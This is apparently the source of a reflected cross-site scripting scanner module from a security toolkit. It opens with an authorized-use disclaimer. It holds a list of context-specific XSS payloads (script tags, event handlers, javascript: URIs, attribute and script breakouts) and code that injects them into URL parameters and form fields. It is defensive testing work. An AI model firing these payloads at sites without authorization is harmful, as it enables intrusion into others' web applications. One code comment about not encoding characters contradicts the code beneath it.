"""
ReconX Cross-Site Scripting (XSS) Scanner Module
==================================================

Detects reflected Cross-Site Scripting vulnerabilities by injecting payloads
into URL parameters and HTML form inputs, analyzing reflection contexts, and
testing context-appropriate attack vectors.

⚠️  ETHICAL USE DISCLAIMER
──────────────────────────
This module is provided strictly for **authorized security testing** and
**educational purposes**. You MUST have explicit, written permission from the
asset owner before running any scan. Unauthorized testing against systems you
do not own or have permission to test is **illegal** and may violate computer
fraud and abuse laws (e.g., CFAA, CMA, and similar legislation worldwide).
The authors assume no liability for misuse.

Copyright © 2026 ReconX Project. All rights reserved.
"""

from __future__ import annotations

import asyncio
import re
from datetime import datetime, timezone
from html.parser import HTMLParser
from typing import Any
from urllib.parse import (
    parse_qs,
    quote,
    unquote,
    urlencode,
    urljoin,
    urlparse,
    urlunparse,
)

from reconx.core.logger import get_module_logger
from reconx.core.models import ModuleResult, XSSResult
from reconx.modules.base import ReconModule
from reconx.utils.network import fetch_url

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

XSS_CANARY: str = "rx7k3m"
"""Unique canary token injected to detect reflection points."""

XSS_PAYLOADS: dict[str, list[str]] = {
    # ── HTML body context ──────────────────────────────────────────────
    "html-body": [
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(1)>',
        '<body onload=alert(1)>',
        '<details open ontoggle=alert(1)>',
        '<marquee onstart=alert(1)>',
    ],
    # ── HTML attribute context ─────────────────────────────────────────
    "html-attribute": [
        '" onmouseover="alert(1)"',
        "' onfocus='alert(1)' autofocus='",
        '" autofocus onfocus="alert(1)"',
        "' onmouseover='alert(1)' '",
        '" style="background:url(javascript:alert(1))"',
    ],
    # ── JavaScript context ─────────────────────────────────────────────
    "javascript": [
        "</script><script>alert(1)</script>",
        "'-alert(1)-'",
        "\"-alert(1)-\"",
        "';alert(1);//",
        "\";alert(1);//",
    ],
    # ── URL / href context ─────────────────────────────────────────────
    "url": [
        "javascript:alert(1)",
        "javascript:alert(1)//",
        "data:text/html,<script>alert(1)</script>",
        "javascript:alert(document.domain)",
    ],
}

# ---------------------------------------------------------------------------
# HTML Parsers
# ---------------------------------------------------------------------------


class ReflectionHTMLParser(HTMLParser):
    """Parse an HTML document and locate where a canary string is reflected.

    After feeding HTML content, *contexts* contains a deduplicated set of
    reflection context labels:

    - ``html-body``      — canary appears in raw text content
    - ``html-attribute`` — canary appears inside an element attribute value
    - ``javascript``     — canary appears inside a ``<script>`` block
    - ``url``            — canary appears in an href / src / action attribute
                           whose value starts with a URL-like scheme
    """

    URL_ATTRS: frozenset[str] = frozenset({"href", "src", "action", "formaction", "data", "poster"})

    def __init__(self, canary: str) -> None:
        super().__init__()
        self.canary: str = canary.lower()
        self.contexts: set[str] = set()
        self._in_script: bool = False

    # -- tag handling -------------------------------------------------------

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag == "script":
            self._in_script = True
        for attr_name, attr_value in attrs:
            if attr_value is None:
                continue
            lower_val = attr_value.lower()
            if self.canary not in lower_val:
                continue
            # Determine sub-context
            if attr_name in self.URL_ATTRS:
                self.contexts.add("url")
            else:
                self.contexts.add("html-attribute")

    def handle_endtag(self, tag: str) -> None:
        if tag == "script":
            self._in_script = False

    def handle_data(self, data: str) -> None:
        if self.canary not in data.lower():
            return
        if self._in_script:
            self.contexts.add("javascript")
        else:
            self.contexts.add("html-body")

    def handle_comment(self, data: str) -> None:
        # Canary reflected inside HTML comments is generally not exploitable,
        # but we still flag it under html-body for completeness.
        if self.canary in data.lower():
            self.contexts.add("html-body")

    def error(self, message: str) -> None:  # pragma: no cover – required override
        pass


class FormParser(HTMLParser):
    """Extract ``<form>`` elements and their input fields from raw HTML.

    After feeding HTML, *forms* is a list of dicts with keys:

    - ``action``  — the form's action URL (may be empty string)
    - ``method``  — ``GET`` or ``POST``
    - ``inputs``  — list of ``{"name": ..., "type": ..., "value": ...}``
    """

    def __init__(self, base_url: str) -> None:
        super().__init__()
        self.base_url: str = base_url
        self.forms: list[dict[str, Any]] = []
        self._current_form: dict[str, Any] | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        attr_dict: dict[str, str] = {k: (v or "") for k, v in attrs}

        if tag == "form":
            raw_action = attr_dict.get("action", "")
            action = urljoin(self.base_url, raw_action) if raw_action else self.base_url
            self._current_form = {
                "action": action,
                "method": attr_dict.get("method", "GET").upper(),
                "inputs": [],
            }
            return

        if self._current_form is not None and tag in {"input", "textarea", "select"}:
            name = attr_dict.get("name", "")
            if name:
                self._current_form["inputs"].append(
                    {
                        "name": name,
                        "type": attr_dict.get("type", "text"),
                        "value": attr_dict.get("value", ""),
                    }
                )

    def handle_endtag(self, tag: str) -> None:
        if tag == "form" and self._current_form is not None:
            self.forms.append(self._current_form)
            self._current_form = None

    def error(self, message: str) -> None:  # pragma: no cover
        pass


# ---------------------------------------------------------------------------
# XSS Scanner Module
# ---------------------------------------------------------------------------


class XSSScanner(ReconModule):
    """Cross-site scripting vulnerability scanner.

    Scans reflected XSS in URL query parameters and HTML form inputs by:

    1. Collecting candidate URLs from the target and ``context['dirbrute']``.
    2. Parsing HTML forms from each discovered page.
    3. Injecting a unique canary to map reflection contexts.
    4. Firing context-appropriate payloads and confirming reflection.

    Results are stored in ``context['xss']`` for downstream modules.
    """

    name: str = "xss"
    description: str = "Cross-site scripting vulnerability scanner"

    def __init__(self, config: Any) -> None:
        super().__init__(config)
        self.logger = get_module_logger(self.name)
        self._semaphore: asyncio.Semaphore | None = None

    # -- public API ---------------------------------------------------------

    async def run(
        self,
        target: str,
        context: dict[str, Any],
    ) -> ModuleResult:
        """Pipeline entry point."""
        return await self.execute(target, context)

    async def execute(
        self,
        target: str,
        context: dict[str, Any],
    ) -> ModuleResult:
        """Run the XSS scan against *target*.

        Parameters
        ----------
        target:
            The base URL to scan (e.g. ``https://example.com``).
        context:
            Shared context dict populated by earlier modules.  This scanner
            reads ``context['dirbrute']`` (list of discovered URLs) and writes
            ``context['xss']`` with its findings.

        Returns
        -------
        ModuleResult
            Aggregated scan result with a list of :class:`XSSResult` items.
        """
        start_time = datetime.now(timezone.utc)
        results: list[XSSResult] = []

        try:
            self._semaphore = asyncio.Semaphore(self.max_concurrency)

            # 1. Gather candidate URLs ─────────────────────────────────────
            candidate_urls = self._collect_candidate_urls(target, context)
            self.logger.info(
                "Collected %d candidate URL(s) for XSS testing", len(candidate_urls)
            )

            # 2. Fetch the target page and extract forms ───────────────────
            forms = await self._extract_forms(target)
            self.logger.info(
                "Extracted %d form(s) from target page", len(forms)
            )

            # 3. Test URL parameters ───────────────────────────────────────
            param_tasks: list[asyncio.Task[list[XSSResult]]] = []
            for url in candidate_urls:
                parsed = urlparse(url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                if not params:
                    continue
                for param_name in params:
                    task = asyncio.create_task(
                        self._test_parameter(
                            url=url,
                            param_name=param_name,
                            method="GET",
                        )
                    )
                    param_tasks.append(task)

            # 4. Test form inputs ──────────────────────────────────────────
            form_tasks: list[asyncio.Task[list[XSSResult]]] = []
            for form in forms:
                for inp in form["inputs"]:
                    # Skip non-text-like inputs
                    if inp["type"] in {"hidden", "submit", "button", "image", "file", "reset"}:
                        continue
                    task = asyncio.create_task(
                        self._test_form_input(
                            form_action=form["action"],
                            form_method=form["method"],
                            form_inputs=form["inputs"],
                            target_input_name=inp["name"],
                        )
                    )
                    form_tasks.append(task)

            # 5. Await all tasks ───────────────────────────────────────────
            all_tasks = param_tasks + form_tasks
            if all_tasks:
                task_results = await asyncio.gather(*all_tasks, return_exceptions=True)
                for res in task_results:
                    if isinstance(res, BaseException):
                        self.logger.error("Task failed: %s", res)
                        continue
                    results.extend(res)

            self.logger.info(
                "XSS scan complete — %d finding(s) across %d test(s)",
                len(results),
                len(all_tasks),
            )

            # 6. Store in shared context ───────────────────────────────────
            context["xss"] = [self._result_to_dict(r) for r in results]

            end_time = datetime.now(timezone.utc)
            return ModuleResult(
                module_name=self.name,
                results=results,
                start_time=start_time,
                end_time=end_time,
                status="completed",
                error=None,
                result_count=len(results),
            )

        except Exception as exc:
            self.logger.exception("XSS scanner encountered a fatal error")
            end_time = datetime.now(timezone.utc)
            context.setdefault("xss", [])
            return ModuleResult(
                module_name=self.name,
                results=results,
                start_time=start_time,
                end_time=end_time,
                status="error",
                error=str(exc),
                result_count=len(results),
            )

    # -- internal helpers ---------------------------------------------------

    def _collect_candidate_urls(
        self,
        target: str,
        context: dict[str, Any],
    ) -> list[str]:
        """Build deduplicated list of URLs to test.

        Sources:
        - The *target* URL itself (if it has query params).
        - URLs discovered by the directory brute-force module
          (``context['dirbrute']``).
        """
        seen: set[str] = set()
        urls: list[str] = []

        def _add(u: str) -> None:
            normalized = u.split("#")[0]  # strip fragment
            if normalized and normalized not in seen:
                seen.add(normalized)
                urls.append(normalized)

        _add(target)

        dirbrute_results: list[Any] = context.get("dirbrute", [])
        for entry in dirbrute_results:
            if isinstance(entry, dict):
                url_val = entry.get("url", "")
            elif isinstance(entry, str):
                url_val = entry
            else:
                continue
            if url_val:
                _add(url_val)

        return urls

    async def _extract_forms(self, url: str) -> list[dict[str, Any]]:
        """Fetch *url* and return parsed forms."""
        async with self._semaphore:  # type: ignore[union-attr]
            status, body, _ = await fetch_url(url, timeout=int(self.timeout))
        if status == 0 or not body:
            return []
        try:
            parser = FormParser(url)
            parser.feed(body)
            return parser.forms
        except Exception as exc:
            self.logger.warning("Form parsing failed for %s: %s", url, exc)
            return []

    async def _test_parameter(
        self,
        url: str,
        param_name: str,
        method: str,
    ) -> list[XSSResult]:
        """Test a single URL query parameter for reflected XSS."""
        results: list[XSSResult] = []

        # Step 1 — inject canary and detect reflection contexts
        contexts = await self._detect_reflection_contexts(
            url=url,
            param_name=param_name,
            method=method,
        )
        if not contexts:
            return results

        self.logger.debug(
            "Canary reflected in %s for param '%s' on %s",
            contexts,
            param_name,
            url,
        )

        # Step 2 — try payloads for each detected context
        for ctx in contexts:
            payloads = XSS_PAYLOADS.get(ctx, [])
            for payload in payloads:
                reflected = await self._inject_and_check(
                    url=url,
                    param_name=param_name,
                    payload=payload,
                    method=method,
                )
                if reflected:
                    severity = self._assess_severity(ctx, payload)
                    result = XSSResult(
                        url=url,
                        parameter=param_name,
                        method=method,
                        payload=payload,
                        context=ctx,
                        reflected=True,
                        severity=severity,
                    )
                    results.append(result)
                    self.logger.warning(
                        "XSS FOUND — %s | param=%s | ctx=%s | severity=%s",
                        url,
                        param_name,
                        ctx,
                        severity,
                    )
                    # One confirmed payload per context is enough
                    break

        return results

    async def _test_form_input(
        self,
        form_action: str,
        form_method: str,
        form_inputs: list[dict[str, str]],
        target_input_name: str,
    ) -> list[XSSResult]:
        """Test a single form input field for reflected XSS.

        Constructs the form submission URL (GET) or body (POST — approximated
        via GET for simplicity in a reflected-XSS scanner) and checks for
        reflection of the canary / payloads.
        """
        results: list[XSSResult] = []

        # Build the test URL by appending form inputs as query params
        # (suitable for GET; POST reflected XSS follows the same reflection
        # detection heuristic when the server echoes input back).
        test_url = self._build_form_url(
            form_action, form_inputs, target_input_name, XSS_CANARY
        )

        contexts = await self._detect_reflection_contexts_raw(test_url)
        if not contexts:
            return results

        self.logger.debug(
            "Canary reflected in %s for form input '%s' on %s",
            contexts,
            target_input_name,
            form_action,
        )

        for ctx in contexts:
            payloads = XSS_PAYLOADS.get(ctx, [])
            for payload in payloads:
                payload_url = self._build_form_url(
                    form_action, form_inputs, target_input_name, payload
                )
                reflected = await self._fetch_and_check_reflection(
                    payload_url, payload
                )
                if reflected:
                    severity = self._assess_severity(ctx, payload)
                    result = XSSResult(
                        url=form_action,
                        parameter=target_input_name,
                        method=form_method,
                        payload=payload,
                        context=ctx,
                        reflected=True,
                        severity=severity,
                    )
                    results.append(result)
                    self.logger.warning(
                        "XSS FOUND (form) — %s | input=%s | ctx=%s | severity=%s",
                        form_action,
                        target_input_name,
                        ctx,
                        severity,
                    )
                    break

        return results

    # -- reflection detection -----------------------------------------------

    async def _detect_reflection_contexts(
        self,
        url: str,
        param_name: str,
        method: str,
    ) -> set[str]:
        """Inject the canary into *param_name* and return reflection contexts."""
        canary_url = self._inject_param(url, param_name, XSS_CANARY)
        return await self._detect_reflection_contexts_raw(canary_url)

    async def _detect_reflection_contexts_raw(self, url: str) -> set[str]:
        """Fetch *url* and determine where the canary is reflected."""
        async with self._semaphore:  # type: ignore[union-attr]
            status, body, _ = await fetch_url(url, timeout=int(self.timeout))
        if status == 0 or not body:
            return set()

        # Quick check — is the canary present at all?
        if XSS_CANARY not in body.lower():
            return set()

        try:
            parser = ReflectionHTMLParser(XSS_CANARY)
            parser.feed(body)
            return parser.contexts
        except Exception as exc:
            self.logger.debug("Reflection parser error: %s", exc)
            # Fallback: if the canary is in the body we assume html-body
            return {"html-body"}

    async def _inject_and_check(
        self,
        url: str,
        param_name: str,
        payload: str,
        method: str,
    ) -> bool:
        """Inject *payload* into *param_name* and return True if reflected."""
        injected_url = self._inject_param(url, param_name, payload)
        return await self._fetch_and_check_reflection(injected_url, payload)

    async def _fetch_and_check_reflection(
        self,
        url: str,
        payload: str,
    ) -> bool:
        """Fetch *url* and check whether *payload* is reflected verbatim."""
        async with self._semaphore:  # type: ignore[union-attr]
            status, body, _ = await fetch_url(url, timeout=int(self.timeout))
        if status == 0 or not body:
            return False

        # Check for unencoded reflection of the payload
        return payload in body

    # -- URL manipulation ---------------------------------------------------

    @staticmethod
    def _inject_param(url: str, param_name: str, value: str) -> str:
        """Return a copy of *url* with *param_name* set to *value*."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[param_name] = [value]
        # Rebuild query string — don't encode special chars so we can detect
        # unencoded reflection (the server may or may not encode).
        query_parts: list[str] = []
        for k, vals in params.items():
            for v in vals:
                query_parts.append(f"{quote(k, safe='')}={quote(v, safe='')}")
        new_query = "&".join(query_parts)
        return urlunparse(parsed._replace(query=new_query))

    @staticmethod
    def _build_form_url(
        action: str,
        inputs: list[dict[str, str]],
        target_name: str,
        inject_value: str,
    ) -> str:
        """Build a GET URL that simulates a form submission.

        All inputs are included; the *target_name* input receives
        *inject_value* while others keep their default values.
        """
        parsed = urlparse(action)
        query_parts: list[str] = []
        for inp in inputs:
            name = inp["name"]
            if name == target_name:
                val = inject_value
            else:
                val = inp.get("value", "")
            query_parts.append(f"{quote(name, safe='')}={quote(val, safe='')}")
        new_query = "&".join(query_parts)
        return urlunparse(parsed._replace(query=new_query))

    # -- severity assessment ------------------------------------------------

    @staticmethod
    def _assess_severity(context: str, payload: str) -> str:
        """Heuristically rate the severity of a confirmed XSS finding.

        Returns one of ``critical``, ``high``, ``medium``, or ``low``.
        """
        # <script> injection in body or breaking out of a script block
        if context == "html-body" and "<script" in payload.lower():
            return "critical"
        if context == "javascript" and "</script>" in payload.lower():
            return "critical"

        # Event-handler injection (img/svg onerror, onload, etc.)
        if re.search(r"\bon\w+=", payload, re.IGNORECASE):
            if context in {"html-body", "html-attribute"}:
                return "high"

        # javascript: URI scheme
        if context == "url" and payload.lower().startswith("javascript:"):
            return "high"

        # Inline JS execution via attribute breakout
        if context == "html-attribute":
            return "medium"

        # JS context string breakout without full script injection
        if context == "javascript":
            return "medium"

        return "low"

    # -- serialisation helper -----------------------------------------------

    @staticmethod
    def _result_to_dict(result: XSSResult) -> dict[str, Any]:
        """Convert an :class:`XSSResult` to a plain dict for context storage."""
        return {
            "url": result.url,
            "parameter": result.parameter,
            "method": result.method,
            "payload": result.payload,
            "context": result.context,
            "reflected": result.reflected,
            "severity": result.severity,
        }
